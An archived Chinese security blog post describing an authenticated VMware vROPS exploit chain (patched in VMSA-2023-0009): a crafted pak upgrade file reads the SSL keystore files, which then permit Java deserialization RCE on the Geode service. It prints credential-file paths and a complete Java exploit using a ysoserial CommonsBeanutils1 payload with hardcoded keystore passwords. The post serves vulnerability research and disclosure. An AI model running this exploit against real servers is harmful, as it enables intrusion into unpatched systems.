---
title: VMware vROPS 文件读取到反序列化RCE | Y4er
author: Y4er
blog_name: Y4er's Blog
blog_url: https://y4er.com/
source_url: https://y4er.com/posts/vmware-vrops-fileread-to-rce
published_at: '2023-04-12'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- vROPS
- RCE
- 反序列化
- Java
summary: 配置调试 修改/opt/vmware/etc/vmware-vcops-firewall.conf配置文件，修改加上自己的端口然后vmware-vcops-firewall restart开防火墙。
license: 版权归原作者所有
content_hash: sha256:1f512e00576971c609402d144f273416d8920ac71a6ead7623bab34d8af54862
---

> **原文标题**：VMware vROPS 文件读取到反序列化RCE | Y4er
> **作者 / 博客**：Y4er（[Y4er's Blog](https://y4er.com/)）
> **原文链接**：<https://y4er.com/posts/vmware-vrops-fileread-to-rce>
> **发布日期**：2023-04-12 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[← 全部文章](/posts/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)

# VMware vROPS 文件读取到反序列化RCE

配置调试 修改/opt/vmware/etc/vmware-vcops-firewall.conf配置文件，修改加上自己的端口然后vmware-vcops-firewall restart开防火墙。

Y4er2023年4月12日更新于 2023年12月8日4 分钟阅读

[#vROPS](/tags/vROPS/)[#RCE](/tags/RCE/)[#反序列化](/tags/%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96/)[#Java](/tags/Java/)

文章目录

[前言](#前言)[架构](#架构)[配置调试](#配置调试)[漏洞](#漏洞)[串起来](#串起来)[总结](#总结)

官方已经发布漏洞补丁 <https://www.vmware.com/security/advisories/VMSA-2023-0009.html> 公开文章

## 前言

这个漏洞是在年初挖洞的时候发现的，后台洞，需要授权，比较鸡肋。

安装过程直接导入下一步，启动后等5分钟让他初始化配置，然后访问web就行了。默认root密码为空。

## 架构

![image.png](./images/01.webp)

有GEODE/Gemfire服务，web是apache jk反代。web服务有tomcat的，也有fatjar的。

## 配置调试

修改`/opt/vmware/etc/vmware-vcops-firewall.conf`配置文件，修改加上自己的端口然后`vmware-vcops-firewall restart`开防火墙。

web调试的话分为不同的方式，比如casa的tomcat服务，就要改`/usr/lib/vmware-casa/casa-webapp/bin/setenv.sh`，而analysis服务需要改`/usr/lib/vmware-vcops/user/conf/analytics/wrapper.conf`

## 漏洞

这个漏洞的挖掘思路并不是由文件读取开始的，而是由geode开始的。审查了geode框架的多个历史cve和文档，发现该框架是一个缓存框架，历史cve中有多个反序列化漏洞，文档中也提到了[数据序列化的多种方式](https://geode.apache.org/docs/guide/114/developing/data_serialization/chapter_overview.html#data_serialization)，其中包括标准的java反序列化。

下载geode本地调试之后发现，默认配置就可以反序列化rce

```
.\gfsh.bat
start locator --name=locator1
start server --name=server1
```

locator port 10334 server port 40404

![image.png](./images/02.webp)

向服务中发送恶意序列化数据之后，弹出记事本。

![image.png](./images/03.webp)

可能是因为反序列化在该框架中的必要性，官方给的反序列化建议是让客户自己配置反序列化过滤器：`serializable-object-filter`和`validate-serializable-objects`属性。默认为空。

那么由此一来，我岂不是直接能在vROPS上rce？在我尝试之后发现，vROPS存在ssl双向认证，[官方文档在这](https://geode.apache.org/docs/guide/114/managing/security/implementing_ssl.html)。证书配置路径在

```
/storage/vcops/user/conf/ssl/storePass.properties
/storage/vcops/user/conf/ssl/tcserver.keystore
/storage/vcops/user/conf/ssl/tcserver.truststore
```

有双向认证，导致socket数据包发不过去，然后我的思路转变为寻找任意文件读取。

在`com.vmware.vcops.casa.upgrade.pak.controller.PakMetadataController#doGetIcon`中

![image.png](./images/04.webp)

根据pakid寻找文件返回给resp，retrievePakIcon中调用`this.pakCommand.queryDetailsOfStagedPak(pakID, locales)`寻找pakicon字段对应的文件路径

![image.png](./images/05.webp)

pakCommand由spring bean注入

![image.png](./images/06.webp)

`queryDetailsOfStagedPak()`调用vcopsPakManager.py

![image.png](./images/07.webp)

也就是说`PakMetadataController#doGetIcon`这个功能核心点是由py脚本实现的。反向查找该脚本调用，寻找pakID可控点发现

<https://192.168.1.166/ui/>

![image.png](./images/08.webp)

点击添加

![image.png](./images/09.webp)

pak是一个压缩包

![image.png](./images/10.png)

随便拖出来一个查看结构

![image.png](./images/11.webp)

其中manifest.txt中pak_icon字段对应`com.vmware.vcops.casa.upgrade.pak.PakManDetail#getPakIcon`字段

![image.png](./images/12.webp)

将其修改为我们要读的ssl双向认证文件，即可实现任意文件读取。

![image.png](./images/13.webp)

点击下一步实现任意文件读取

![image.png](./images/14.webp)

或者通过对应的api来下载二进制文件

![image.png](./images/15.webp)

## 串起来

读取这三个ssl双向认证文件之后即可rce

```
/storage/vcops/user/conf/ssl/storePass.properties
/storage/vcops/user/conf/ssl/tcserver.keystore
/storage/vcops/user/conf/ssl/tcserver.truststore
```

exp

```java
import ysoserial.Serializer;
import ysoserial.payloads.CommonsBeanutils1;

import javax.net.ssl.SSLSocketFactory;
import java.io.DataOutputStream;
import java.io.OutputStream;
import java.io.Serializable;
import java.net.Socket;

public class SocketTest {
    public static void main(String[] args) throws Exception {
        String host = "192.168.1.166";
//        Socket client = new Socket(host, 40404);
        System.setProperty("javax.net.debug", "ssl,handshake");
        System.setProperty("javax.net.ssl.keyStore", "./tcserver.keystore");
        System.setProperty("javax.net.ssl.keyStorePassword", "c56yJIz+f1R2TcUe5FH8HtkTBlRMIp");
        System.setProperty("javax.net.ssl.trustStore", "./tcserver.truststore");
        System.setProperty("javax.net.ssl.trustStorePassword", "tPZKZ2y4ybbFYVUCzSnJLErkppj3ww");
        SSLSocketFactory sslsocketfactory = (SSLSocketFactory) SSLSocketFactory.getDefault();
        Socket client = sslsocketfactory.createSocket(host, 10000);

        OutputStream outputStream = client.getOutputStream();
        // CommunicationMode 0x64=100=ClientToServer
        outputStream.write(0x64);

        // version 255 0 150
        outputStream.write(0xff);
        outputStream.write(0x0);
        outputStream.write(0x96);

        // valRead REPLY_OK
        outputStream.write(0x3b);

        DataOutputStream dataOutputStream = new DataOutputStream(outputStream);
        // timeout
        dataOutputStream.writeInt(10000);
        // DSCODE SERIALIZABLE
        dataOutputStream.write(0x2c);

        Serializable notepad = (Serializable) new CommonsBeanutils1().getObject("touch /tmp/fuck");
        dataOutputStream.write(Serializer.serialize(notepad));

        dataOutputStream.flush();
        dataOutputStream.close();
        outputStream.flush();
        outputStream.close();
        client.close();
    }
}
```

![image.png](./images/16.webp)

## 总结

一些细节没写到，比如pakCommand到底是怎么处理pak文件的等细节，不过无伤大雅，因为我在审计时就是黑白盒一起测，搞清楚业务点之后串起来。

文笔垃圾，措辞轻浮，内容浅显，操作生疏。不足之处欢迎大师傅们指点和纠正，感激不尽。

[← 上一篇**VMware vROPS RCE of java bean**](/posts/vmware-vrops-rce-of-java-bean/)

[下一篇 →**使用dnspy反编译修改源码**](/posts/modify-code-using-dnspy/)

Continue reading

## 相关文章

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2023年4月12日3 分钟阅读

## [VMware vROPS RCE of java bean](/posts/vmware-vrops-rce-of-java-bean/)

前言 这个漏洞是看了mrme的文章之后 顺手看了看vROPS，发现也存在这个漏洞，于是有此文，漏洞比较简单，下面简单写一下。这是一个授权后的RCE漏洞。

[#Java](/tags/Java/)[#bean](/tags/bean/)[#RCE](/tags/RCE/)[#vROPS](/tags/vROPS/)

[→](/posts/vmware-vrops-rce-of-java-bean/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2020年3月21日4 分钟阅读

## [CVE-2020-10189 Zoho ManageEngine Desktop Central反序列化RCE](/posts/cve-2020-10189-zoho-manageengine-rce/)

漏洞描述 在3月6日，@steventseeley 在twitter上发布了关于 Zoho 企业产品 Zoho ManageEngine Desktop Central 中的反序列化远程代码执行漏洞。

[#Java](/tags/Java/)[#反序列化](/tags/%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96/)[#RCE](/tags/RCE/)

[→](/posts/cve-2020-10189-zoho-manageengine-rce/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2020年2月28日4 分钟阅读

## [Weblogic CVE-2020-2551 IIOP协议反序列化RCE](/posts/weblogic-cve-2020-2551/)

在Weblogic中，默认启用了IIOP，而IIOP的传输也是通过序列化和反序列化的形式来进行的。在Weblogic中RMI-IIOP模型可以借用奇安信观星实验室的一张图来说明。

[#RCE](/tags/RCE/)[#反序列化](/tags/%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96/)[#Java](/tags/Java/)

[→](/posts/weblogic-cve-2020-2551/)
